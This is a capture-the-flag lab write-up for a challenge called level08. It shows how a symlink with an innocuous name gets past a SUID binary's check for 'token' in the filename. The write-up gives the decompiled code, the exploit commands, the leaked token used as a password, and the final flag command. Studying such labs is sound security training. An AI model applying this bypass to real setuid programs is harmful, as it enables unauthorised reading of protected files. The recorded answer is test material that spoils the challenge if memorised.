## 🧩 Solution

### 1️⃣ Inspect files and permissions

Start by listing the directory contents:

```bash id="l08a1"
ls -l
```

You should see:

```id="l08a2"
-rwsr-+ 1 flag08 level08 8617 Mar  5  2016 level08
-r-  1 flag08 flag08    26 Mar  5  2016 token
```

Observations:

* `level08` is **owned by `flag08`**
* The **SUID bit** is set (`rws`)
* The file `token` is readable **only by `flag08`**

Since the binary runs with `flag08` privileges, it may allow us to access protected data.


### 2️⃣ Copy the binary for analysis (optional)

Transfer it to your host machine:

```bash id="l08a3"
scp -P 4242 level08@<vm-ip>:~/level08 .
```

This allows you to inspect it using tools like Ghidra.


### 3️⃣ Analyze the binary logic

Decompiling with Ghidra reveals:

```c id="l08a4"
if (argc == 1) {
    printf("%s [file to read]\n", argv[0]);
    exit(1);
}

if (strstr(argv[1], "token")) {
    printf("You may not access '%s'\n", argv[1]);
    exit(1);
}

int fd = open(argv[1], O_RDONLY);
read(fd, buf, 1024);
write(1, buf, n);
```

### 🔎 What’s happening?

* The program blocks any filename containing `"token"`.
* It only checks the **string provided as input**.
* It does **not resolve symbolic links**.
* It directly opens and reads the file if the check passes.

This creates a classic **symlink bypass vulnerability**.


### 4️⃣ Bypass the filename check

Create a symbolic link pointing to the protected file, but give it a different name:

```bash id="l08a5"
ln -s ~/token /tmp/flag08
```

Now execute the binary using the symlink path:

```bash id="l08a6"
./level08 /tmp/flag08
```

Since `/tmp/flag08` does **not contain** the substring `"token"`, the program allows access.

Output:

```id="l08a7"
quif5eloekouj29ke0vouxean
```

You have successfully read the contents of the protected `token` file.


### 5️⃣ Switch to `flag08` and retrieve the flag

Switch users:

```bash id="l08a8"
su flag08
```

Enter the recovered token as the password:

```id="l08a9"
quif5eloekouj29ke0vouxean
```

Then run:

```bash id="l08a10"
getflag
```

Output:

```id="l08a11"
Check flag. Here is your token : <flag_token>
```